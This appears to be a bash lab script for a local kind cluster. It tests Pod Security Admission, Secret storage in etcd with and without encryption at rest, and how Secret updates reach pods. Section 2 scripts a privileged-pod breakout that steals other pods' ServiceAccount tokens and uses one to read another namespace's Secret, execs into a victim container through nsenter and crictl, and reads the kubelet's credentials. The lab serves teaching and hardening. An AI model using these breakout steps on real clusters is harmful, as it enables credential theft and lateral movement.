#!/usr/bin/env bash
# C20 lab: pod security and Secrets. On a two-node kind cluster: Pod Security Admission levels and modes
# (enforce, warn, audit) and the exact messages; what happens to a Deployment whose pods violate the
# level; what a privileged pod with the host's filesystem and process namespace can do to its node
# (other pods' tokens, the kubelet's credentials); Secrets in etcd without and with encryption at rest
# (aescbc, enabled on the running API server, then existing Secrets rewritten); and how an updated Secret
# reaches a running pod (volume, environment variable, subPath) and immutable Secrets.
# Needs Docker, kind and kubectl. Deletes the cluster at the end (KEEP_CLUSTER=1 keeps it; the encryption
# step changes the API server's manifest, so a kept cluster stays encrypted).
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$HERE"; mkdir -p out
export MSYS_NO_PATHCONV=1
CLUSTER=c20; CTX=kind-c20; BB=busybox:1.37; CP=c20-control-plane; WK=c20-worker
pass=0; fail=0
ok()  { echo "  PASS: $*"; pass=$((pass+1)); }
bad() { echo "  FAIL: $*"; fail=$((fail+1)); }
section() { printf '\n========== %s ==========\n' "$*"; }
WORK="$(mktemp -d)"
cleanup() { [ "${KEEP_CLUSTER:-0}" = 1 ] || kind delete cluster --name $CLUSTER >/dev/null 2>&1; rm -rf "$WORK"; }
trap cleanup EXIT
K() { kubectl --context $CTX "$@"; }
wait_for() { local t=$1 s; shift; s=$(date +%s); until "$@"; do sleep 1; [ $(( $(date +%s) - s )) -ge "$t" ] && return 1; done; return 0; }
printf 'apiVersion: v1\nkind: Config\n' > out/empty.kubeconfig
T() { local t=$1; shift; kubectl --kubeconfig out/empty.kubeconfig --server "$SRV" --insecure-skip-tls-verify --token "$t" "$@"; }
# apply_pod NS NAME SECURITY_YAML: create a busybox pod; prints the API server's answer (warnings included).
apply_pod() {
  printf 'apiVersion: v1\nkind: Pod\nmetadata: {name: %s, namespace: %s}\nspec:\n  terminationGracePeriodSeconds: 1\n%s\n' "$2" "$1" "$3" > "$WORK/pod.yaml"
  K apply -f "$(cygpath -w "$WORK/pod.yaml" 2>/dev/null || echo "$WORK/pod.yaml")" 2>&1 | tr '\n' ' ' | sed 's/  */ /g'
}
PLAIN="  containers: [{name: c, image: $BB, command: [sleep, \"3600\"]}]"
PRIV="  containers: [{name: c, image: $BB, command: [sleep, \"3600\"], securityContext: {privileged: true}}]"
HOSTP="  containers: [{name: c, image: $BB, command: [sleep, \"3600\"], volumeMounts: [{name: h, mountPath: /host}]}]
  volumes: [{name: h, hostPath: {path: /}}]"
GOOD="  securityContext: {runAsNonRoot: true, runAsUser: 1000, seccompProfile: {type: RuntimeDefault}}
  containers: [{name: c, image: $BB, command: [sleep, \"3600\"], securityContext: {allowPrivilegeEscalation: false, capabilities: {drop: [ALL]}}}]"
KE() { K -n kube-system exec etcd-$CP -- etcdctl --cacert=/etc/kubernetes/pki/etcd/ca.crt --cert=/etc/kubernetes/pki/etcd/server.crt --key=/etc/kubernetes/pki/etcd/server.key "$@"; }

section "0. Cluster"
kind get clusters 2>/dev/null | grep -qx $CLUSTER || kind create cluster --config c20-kind.yaml --wait 180s >/dev/null 2>&1 || { bad "kind cluster"; exit 1; }
SRV=$(kubectl config view -o jsonpath="{.clusters[?(@.name==\"$CTX\")].cluster.server}")
if docker exec $CP grep -q encryption-provider-config /etc/kubernetes/manifests/kube-apiserver.yaml; then
  bad "cluster $CLUSTER already has encryption at rest from an earlier KEEP_CLUSTER run; delete it (kind delete cluster --name $CLUSTER) and run again"; exit 1
fi
for n in psa-base psa-restricted psa-audit psa-none victim attacker secrets-demo; do K delete ns $n --wait=true --timeout=120s >/dev/null 2>&1; done
{
echo "  Kubernetes $(K version -o json | tr -d ' \n' | grep -o '"serverVersion":{[^}]*' | grep -o '"gitVersion":"[^"]*' | sed 's/.*"//'); etcd $(K -n kube-system get pod etcd-$CP -o jsonpath='{.spec.containers[0].image}' | sed 's/.*://')"
echo "  API server admission flags: $(docker exec $CP grep -oE -- '--(enable-admission-plugins|admission-control-config-file|encryption-provider-config)=[^ ]*' /etc/kubernetes/manifests/kube-apiserver.yaml | tr '\n' ' ')"
echo "  pod-security labels on default and kube-system: '$(K get ns default kube-system -o jsonpath='{range .items[*]}{.metadata.name}={.metadata.labels}{" "}{end}' | grep -o 'pod-security[^,}]*' | tr '\n' ' ')'"
} | tee "$WORK/s0.txt"

section "1. Pod Security Admission: levels, modes and messages"
K create ns psa-base >/dev/null; K label ns psa-base pod-security.kubernetes.io/enforce=baseline pod-security.kubernetes.io/warn=restricted >/dev/null
K create ns psa-restricted >/dev/null; K label ns psa-restricted pod-security.kubernetes.io/enforce=restricted >/dev/null
K create ns psa-none >/dev/null
{
echo "  baseline, privileged: $(apply_pod psa-base priv "$PRIV")"
echo "  baseline, hostPath:   $(apply_pod psa-base hostp "$HOSTP")"
echo "  baseline, plain busybox (warn=restricted): $(apply_pod psa-base plain "$PLAIN")"
echo "  restricted, plain busybox: $(apply_pod psa-restricted plain "$PLAIN")"
echo "  restricted, compliant pod: $(apply_pod psa-restricted good "$GOOD")"
echo "  no labels, privileged: $(apply_pod psa-none priv "$PRIV")"
} | tee "$WORK/s1.txt"
K -n psa-none wait --for=condition=Ready pod/priv --timeout=120s >/dev/null 2>&1
K -n psa-base wait --for=condition=Ready pod/plain --timeout=120s >/dev/null 2>&1
echo "  dry run: label psa-base enforce=restricted --overwrite --dry-run=server: $(K label ns psa-base pod-security.kubernetes.io/enforce=restricted --overwrite --dry-run=server 2>&1 | tr '\n' ' ' | sed 's/  */ /g'); label afterwards: $(K get ns psa-base -o jsonpath='{.metadata.labels.pod-security\.kubernetes\.io/enforce}')" | tee -a "$WORK/s1.txt"
echo "  no labels, runAsNonRoot: true with a root image (busybox): $(apply_pod psa-none nonroot "  securityContext: {runAsNonRoot: true}
$PLAIN")" | tee -a "$WORK/s1.txt"
nr_state() { local r; r=$(K -n psa-none get pod nonroot -o jsonpath='{.status.containerStatuses[0].state.waiting.reason}' 2>/dev/null); [ -n "$r" ] && [ "$r" != ContainerCreating ]; }; wait_for 90 nr_state
echo "  that pod at the kubelet: $(K -n psa-none get pod nonroot -o jsonpath='{.status.containerStatuses[0].state.waiting.reason}: {.status.containerStatuses[0].state.waiting.message}')" | tee -a "$WORK/s1.txt"
{
echo "  labelling psa-none enforce=restricted while privileged pod 'priv' runs: $(K label ns psa-none pod-security.kubernetes.io/enforce=restricted 2>&1 | tr '\n' ' ' | sed 's/  */ /g')"
echo "  pod 'priv' afterwards: $(K -n psa-none get pod priv -o jsonpath='{.status.phase}')"
} | tee -a "$WORK/s1.txt"
K -n psa-restricted create deployment web --image=$BB --replicas=2 -- sleep 3600 > "$WORK/deploy.txt" 2>&1
fc() { [ -n "$(K -n psa-restricted get events --field-selector reason=FailedCreate -o jsonpath='{.items[0].message}')" ]; }; wait_for 60 fc || bad "no FailedCreate event"; sleep 2
{
echo "  Deployment with a plain pod template in psa-restricted: $(tr '\n' ' ' < "$WORK/deploy.txt" | sed 's/  */ /g' | cut -c1-200)"
echo "  its pods: $(K -n psa-restricted get pods -l app=web --no-headers 2>/dev/null | wc -l); ReplicaSet event: $(K -n psa-restricted get events --field-selector reason=FailedCreate -o jsonpath='{.items[0].message}' | cut -c1-700)"
echo "  Deployment status: $(K -n psa-restricted get deploy web -o jsonpath='{range .status.conditions[*]}{.type}={.status}/{.reason} {end}')"
} | tee -a "$WORK/s1.txt"
grep -q 'baseline, privileged: Error from server (Forbidden): .*violates PodSecurity "baseline:latest": privileged (container "c" must not set securityContext.privileged=true)' "$WORK/s1.txt" \
  && grep -q 'baseline, hostPath: .*violates PodSecurity "baseline:latest": hostPath volumes (volume "h")' "$WORK/s1.txt" \
  && grep -q 'baseline, plain busybox (warn=restricted): Warning: would violate PodSecurity "restricted:latest": allowPrivilegeEscalation != false .*unrestricted capabilities .*runAsNonRoot != true .*seccompProfile .*pod/plain created' "$WORK/s1.txt" \
  && grep -q 'restricted, plain busybox: Error from server (Forbidden): .*violates PodSecurity "restricted:latest": allowPrivilegeEscalation != false .*unrestricted capabilities .*runAsNonRoot != true .*seccompProfile' "$WORK/s1.txt" \
  && grep -q 'dry-run=server: Warning: existing pods in namespace "psa-base" violate the new PodSecurity enforce level "restricted:latest" Warning: plain: .*label afterwards: baseline' "$WORK/s1.txt" \
  && grep -q 'runAsNonRoot: true with a root image (busybox): pod/nonroot created' "$WORK/s1.txt" && grep -q 'that pod at the kubelet: CreateContainerConfigError: container has runAsNonRoot and image will run as root' "$WORK/s1.txt" \
  && grep -q 'restricted, compliant pod: pod/good created' "$WORK/s1.txt" && grep -q 'no labels, privileged: pod/priv created' "$WORK/s1.txt" \
  && grep -q 'while privileged pod .priv. runs: Warning: existing pods in namespace "psa-none" violate the new PodSecurity enforce level "restricted:latest".*namespace/psa-none labeled' "$WORK/s1.txt" \
  && grep -q "pod 'priv' afterwards: Running" "$WORK/s1.txt" \
  && grep -q 'its pods: 0; ReplicaSet event: .*violates PodSecurity "restricted:latest": allowPrivilegeEscalation != false .*unrestricted capabilities .*runAsNonRoot != true .*seccompProfile' "$WORK/s1.txt" \
  && ok "baseline refused privileged and hostPath pods, warn=restricted only warned, restricted refused a plain pod and admitted a hardened one, an unlabelled namespace admitted anything; relabelling warned about running violators without touching them; a server-side dry run listed violators without changing the label; the kubelet refused a root image under runAsNonRoot; a Deployment was accepted but its ReplicaSet could not create pods" \
  || bad "pod security admission"

section "2. What a privileged pod can do to its node"
K create ns victim >/dev/null; K -n victim create sa victim-sa >/dev/null
K -n victim create secret generic victim-db --from-literal=password=victim-s3cr3t >/dev/null
K -n victim create role read-secrets --verb=get --resource=secrets >/dev/null; K -n victim create rolebinding victim-read --role=read-secrets --serviceaccount=victim:victim-sa >/dev/null
K apply -f - >/dev/null <<EOF
apiVersion: v1
kind: Pod
metadata: {name: app, namespace: victim}
spec:
  serviceAccountName: victim-sa
  nodeSelector: {kubernetes.io/hostname: $WK}
  containers: [{name: c, image: $BB, command: [sleep, "3600"]}]
EOF
K create ns attacker >/dev/null
K apply -f - >/dev/null <<EOF
apiVersion: v1
kind: Pod
metadata: {name: breakout, namespace: attacker}
spec:
  hostPID: true
  nodeSelector: {kubernetes.io/hostname: $WK}
  terminationGracePeriodSeconds: 1
  containers: [{name: c, image: $BB, command: [sleep, "3600"], securityContext: {privileged: true}, volumeMounts: [{name: host, mountPath: /host}]}]
  volumes: [{name: host, hostPath: {path: /}}]
EOF
K -n victim wait --for=condition=Ready pod/app --timeout=120s >/dev/null; K -n attacker wait --for=condition=Ready pod/breakout --timeout=120s >/dev/null || bad "breakout pod not ready"
VUID=$(K -n victim get pod app -o jsonpath='{.metadata.uid}')
X() { K -n attacker exec breakout -- sh -c "$1" 2>&1; }
STOLEN=$(X "cat /host/var/lib/kubelet/pods/$VUID/volumes/kubernetes.io~projected/kube-api-access-*/token")
NR=$(X 'n=0; for f in /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/*/token; do cat "$f" >/dev/null 2>&1 || n=$((n+1)); done; echo $n')
NA=$(X 'n=0; for f in /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/*/token; do n=$((n+1)); done; echo $n')
CX='N="nsenter -t 1 -m -u -i -n -p --"; C=$($N crictl ps -q --label io.kubernetes.pod.namespace=victim --label io.kubernetes.pod.name=app | head -1); echo "container=$(echo $C | cut -c1-12)"; $N crictl exec "$C" hostname 2>&1; $N crictl exec "$C" env 2>&1 | grep -c KUBERNETES_SERVICE_HOST'
GOODT=$(K -n psa-restricted get pod good -o jsonpath='{.metadata.uid}')
{
echo "  inside breakout: hostname of the node via chroot: $(X 'chroot /host cat /etc/hostname'); host processes visible: kubelet $(X 'ps -o comm | grep -c kubelet'), containerd $(X 'ps -o comm | grep -c "^containerd$"')"
echo "  ServiceAccount token files of pods on the node: $((NA - NR)) of $NA readable"
K get pods -A -o jsonpath='{range .items[*]}{.metadata.uid} {.metadata.namespace}/{.metadata.name}{"\n"}{end}' > "$WORK/uids.txt"
X 'for f in /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/*/token; do u=${f#/host/var/lib/kubelet/pods/}; u=${u%%/*}; if cat "$f" >/dev/null 2>&1; then r=readable; else r=NOT-readable; fi; d=${f%/token}; echo "$u $r file $(stat -L -c "%a/uid=%u" "$f" 2>&1 | tr " " "_") dir $(stat -c "%a/uid=%u" "$d" 2>&1 | tr " " "_")"; done' > "$WORK/tok.txt"
while read -r u rest; do echo "    $(grep "^$u " "$WORK/uids.txt" | cut -d' ' -f2): $rest"; done < "$WORK/tok.txt"
# crictl exec streams through a port on the node's loopback, so enter PID 1's namespaces (possible with hostPID).
echo "  crictl exec into the victim's container from breakout: $(X "$CX" | tr '\n' ' ')"
echo "  the token not readable through the hostPath view (pod psa-restricted/good), read after nsenter into the node's mount namespace: $(X "f=\$(ls /host/var/lib/kubelet/pods/$GOODT/volumes/kubernetes.io~projected/kube-api-access-*/..data/token); nsenter -t 1 -m -- head -c 10 \${f#/host}")"
X 'echo written-by-breakout > /host/tmp/c20-proof' >/dev/null
echo "  file written from breakout, read on the node: $(docker exec $WK cat /tmp/c20-proof)"
echo "  the victim pod's token, used from outside: $(T "$STOLEN" auth whoami 2>&1 | grep -o 'system:serviceaccount:[^ ]*' | head -1); get secret victim/victim-db: $(T "$STOLEN" -n victim get secret victim-db -o jsonpath='{.data.password}' 2>&1 | base64 -d 2>/dev/null)"
echo "  the kubelet's own credentials: $(X 'grep -E "client-certificate|client-key" /host/etc/kubernetes/kubelet.conf | tr -s " " | tr "\n" " "'); certificate subject: $(X 'chroot /host openssl x509 -noout -subject -in /var/lib/kubelet/pki/kubelet-client-current.pem 2>/dev/null')"
echo "  containers on the node through the host's CRI socket: $(X 'chroot /host crictl ps -q 2>/dev/null | wc -l')"
} | tee "$WORK/s2.txt"
grep -q "hostname of the node via chroot: $WK" "$WORK/s2.txt" && grep -qE 'kubelet [1-9]' "$WORK/s2.txt" \
  && grep -qE 'token files of pods on the node: ([2-9]|[1-9][0-9]) of [0-9]+ readable' "$WORK/s2.txt" && grep -q 'victim/app: readable file 644/uid=0' "$WORK/s2.txt" && grep -q 'psa-restricted/good: NOT-readable' "$WORK/s2.txt" \
  && grep -qE 'crictl exec into the victim.s container from breakout: container=[0-9a-f]+ app 1 ' "$WORK/s2.txt" && grep -q "node's mount namespace: eyJhbGciOi" "$WORK/s2.txt" && grep -q 'read on the node: written-by-breakout' "$WORK/s2.txt" \
  && grep -q 'used from outside: system:serviceaccount:victim:victim-sa; get secret victim/victim-db: victim-s3cr3t' "$WORK/s2.txt" \
  && grep -qE "certificate subject: subject=O ?= ?system:nodes, CN ?= ?system:node:$WK" "$WORK/s2.txt" \
  && ok "a privileged pod with hostPID and the host's root filesystem saw the node's processes, read $((NA - NR)) of the $NA ServiceAccount token files on the node (and used another namespace's token to read its Secret), exec'd into another namespace's container through the CRI, wrote to the node's filesystem, and reached the kubelet's credentials" \
  || bad "privileged pod"

section "3. Secrets: base64, and plain text in etcd"
K create ns secrets-demo >/dev/null
K -n secrets-demo create secret generic before-enc --from-literal=password=plain-in-etcd >/dev/null
{
echo "  kubectl get secret -o yaml shows: data.password=$(K -n secrets-demo get secret before-enc -o jsonpath='{.data.password}') (base64 of '$(K -n secrets-demo get secret before-enc -o jsonpath='{.data.password}' | base64 -d)')"
echo "  in etcd: first bytes $(KE get /registry/secrets/secrets-demo/before-enc --print-value-only | head -c 4 | od -An -c | tr -s ' '), contains the password: $(KE get /registry/secrets/secrets-demo/before-enc --print-value-only | grep -a -c plain-in-etcd)"
} | tee "$WORK/s3.txt"
grep -q "data.password=cGxhaW4taW4tZXRjZA== (base64 of 'plain-in-etcd')" "$WORK/s3.txt" && grep -q 'contains the password: 1' "$WORK/s3.txt" \
  && ok "a Secret's value is only base64-encoded in the API, and stored readable in etcd without encryption at rest" \
  || bad "secrets in etcd"

section "4. Encryption at rest (aescbc), enabled on the running API server"
KEY=$(head -c 32 /dev/urandom | base64)
cat > "$WORK/enc.yaml" <<EOF
apiVersion: apiserver.config.k8s.io/v1
kind: EncryptionConfiguration
resources:
  - resources: [secrets]
    providers:
      - aescbc:
          keys: [{name: key1, secret: $KEY}]
      - identity: {}
EOF
# The file goes under /etc/kubernetes/pki because kind's API server pod already mounts that directory.
docker cp "$(cygpath -w "$WORK/enc.yaml" 2>/dev/null || echo "$WORK/enc.yaml")" $CP:/etc/kubernetes/pki/encryption-config.yaml
APIC0=$(docker exec $CP crictl ps -q --name kube-apiserver)
docker exec $CP sh -c "grep -q encryption-provider-config /etc/kubernetes/manifests/kube-apiserver.yaml || sed -i 's#^    - --authorization-mode=#    - --encryption-provider-config=/etc/kubernetes/pki/encryption-config.yaml\n    - --authorization-mode=#' /etc/kubernetes/manifests/kube-apiserver.yaml"
T0=$(date +%s); sleep 5
api_new() { local c; c=$(docker exec $CP crictl ps -q --name kube-apiserver 2>/dev/null); [ -n "$c" ] && [ "$c" != "$APIC0" ] && K get --raw /readyz >/dev/null 2>&1; }
wait_for 240 api_new || bad "API server did not come back with the encryption config"; TR=$(( $(date +%s) - T0 ))
K -n secrets-demo create secret generic after-enc --from-literal=password=encrypted-in-etcd >/dev/null
{
echo "  API server back with --encryption-provider-config after $TR s"
echo "  new Secret after-enc in etcd: prefix '$(KE get /registry/secrets/secrets-demo/after-enc --print-value-only | head -c 23 | tr -d '\0')', contains the password: $(KE get /registry/secrets/secrets-demo/after-enc --print-value-only | grep -a -c encrypted-in-etcd)"
echo "  through the API: $(K -n secrets-demo get secret after-enc -o jsonpath='{.data.password}' | base64 -d)"
echo "  old Secret before-enc still: prefix '$(KE get /registry/secrets/secrets-demo/before-enc --print-value-only | head -c 4 | tr -d '\0')', contains the password: $(KE get /registry/secrets/secrets-demo/before-enc --print-value-only | grep -a -c plain-in-etcd)"
} | tee "$WORK/s4.txt"
# Count Secrets whose stored value does not start with the encryption prefix.
unenc() { local n=0 k; for k in $(KE get /registry/secrets --prefix --keys-only | grep .); do [ "$(KE get "$k" --print-value-only | head -c 8)" = "k8s:enc:" ] || n=$((n+1)); done; echo $n; }
U0=$(unenc); TOTAL=$(KE get /registry/secrets --prefix --keys-only | grep -c .)
K get secrets -A -o json | K replace -f - > "$WORK/replace.txt" 2>&1; RERR=$(grep -c -i 'error' "$WORK/replace.txt"); RDONE=$(grep -c 'replaced' "$WORK/replace.txt")
echo "  after rewriting every Secret (get -o json | replace): before-enc prefix '$(KE get /registry/secrets/secrets-demo/before-enc --print-value-only | head -c 23 | tr -d '\0')', contains the password: $(KE get /registry/secrets/secrets-demo/before-enc --print-value-only | grep -a -c plain-in-etcd); Secrets stored without the k8s:enc: prefix: $U0 of $TOTAL before the rewrite, $(unenc) after; replace: $RDONE replaced, $RERR errors" | tee -a "$WORK/s4.txt"
grep -q "new Secret after-enc in etcd: prefix 'k8s:enc:aescbc:v1:key1:', contains the password: 0" "$WORK/s4.txt" && grep -q 'through the API: encrypted-in-etcd' "$WORK/s4.txt" \
  && grep -q "old Secret before-enc still: prefix 'k8s', contains the password: 1" "$WORK/s4.txt" \
  && grep -q "after rewriting every Secret .*before-enc prefix 'k8s:enc:aescbc:v1:key1:', contains the password: 0" "$WORK/s4.txt" \
  && grep -qE 'without the k8s:enc: prefix: [1-9][0-9]* of [0-9]+ before the rewrite, 0 after; replace: [1-9][0-9]* replaced, 0 errors' "$WORK/s4.txt" \
  && ok "with an EncryptionConfiguration the API server wrote new Secrets as k8s:enc:aescbc:v1:key1, served them decrypted, left existing ones in plain text until they were rewritten" \
  || bad "encryption at rest"

section "5. Updating a Secret under a running pod; immutable Secrets"
K -n secrets-demo create secret generic app-config --from-literal=token=v1 >/dev/null
K apply -f - >/dev/null <<EOF
apiVersion: v1
kind: Pod
metadata: {name: reader, namespace: secrets-demo}
spec:
  terminationGracePeriodSeconds: 1
  containers:
    - name: c
      image: $BB
      command: [sleep, "3600"]
      env: [{name: TOKEN, valueFrom: {secretKeyRef: {name: app-config, key: token}}}]
      volumeMounts:
        - {name: s, mountPath: /etc/secret}
        - {name: s, mountPath: /etc/token-subpath, subPath: token}
  volumes: [{name: s, secret: {secretName: app-config}}]
EOF
K -n secrets-demo wait --for=condition=Ready pod/reader --timeout=120s >/dev/null || bad "reader not ready"
R() { K -n secrets-demo exec reader -- sh -c "$1" 2>/dev/null; }
echo "  secret volume filesystem: $(R 'grep " /etc/secret " /proc/mounts' | awk '{print $3}'); subPath mount filesystem: $(R 'grep " /etc/token-subpath " /proc/mounts' | awk '{print $3}')" | tee "$WORK/s5a.txt"
head -c 1100000 /dev/zero > "$WORK/big.bin"
echo "  a Secret of 1,100,000 bytes: $(K -n secrets-demo create secret generic too-big --from-file=big=$(cygpath -w "$WORK/big.bin" 2>/dev/null || echo "$WORK/big.bin") 2>&1 | grep -o 'Too long: .*' | head -1 | cut -c1-120)" | tee -a "$WORK/s5a.txt"
echo "  before: volume $(R 'cat /etc/secret/token'), env $(R 'echo $TOKEN'), subPath $(R 'cat /etc/token-subpath'); volume file is a link: $(R 'ls -l /etc/secret/ | grep token | awk "{print \$9, \$10, \$11}"')" | tee "$WORK/s5.txt"
K -n secrets-demo create secret generic app-config --from-literal=token=v2 --dry-run=client -o yaml | K replace -f - >/dev/null; T0=$(date +%s)
updated() { [ "$(R 'cat /etc/secret/token')" = v2 ]; }; wait_for 240 updated || bad "volume not updated within 240 s"; TU=$(( $(date +%s) - T0 ))
K -n secrets-demo create secret generic frozen --from-literal=k=1 --dry-run=client -o yaml | sed 's/^kind: Secret/immutable: true\nkind: Secret/' | K apply -f - >/dev/null
{
echo "  after updating the Secret to v2: volume v2 after $TU s; env $(R 'echo $TOKEN'), subPath $(R 'cat /etc/token-subpath')"
echo "  immutable Secret frozen, changed: $(K -n secrets-demo create secret generic frozen --from-literal=k=2 --dry-run=client -o yaml | sed 's/^kind: Secret/immutable: true\nkind: Secret/' | K apply -f - 2>&1 | grep -o 'field is immutable when .*\|Forbidden.*' | head -1 | cut -c1-160)"
} | tee -a "$WORK/s5.txt"
grep -q 'secret volume filesystem: tmpfs' "$WORK/s5a.txt" && grep -q 'Too long: may not be more than 1048576 bytes' "$WORK/s5a.txt" \
  && grep -q 'before: volume v1, env v1, subPath v1; volume file is a link: token -> ..data/token' "$WORK/s5.txt" \
  && grep -qE 'volume v2 after [0-9]+ s; env v1, subPath v1' "$WORK/s5.txt" && grep -q 'immutable Secret frozen, changed: .*immutable' "$WORK/s5.txt" \
  && ok "the mounted Secret file changed to v2 after $TU s through its ..data link, while the environment variable and the subPath mount kept v1; an immutable Secret refused the change; the volume was tmpfs and a Secret over 1 MiB was refused" \
  || bad "secret updates"

printf '\n%d passed, %d failed\n' "$pass" "$fail"
[ "$fail" = 0 ]
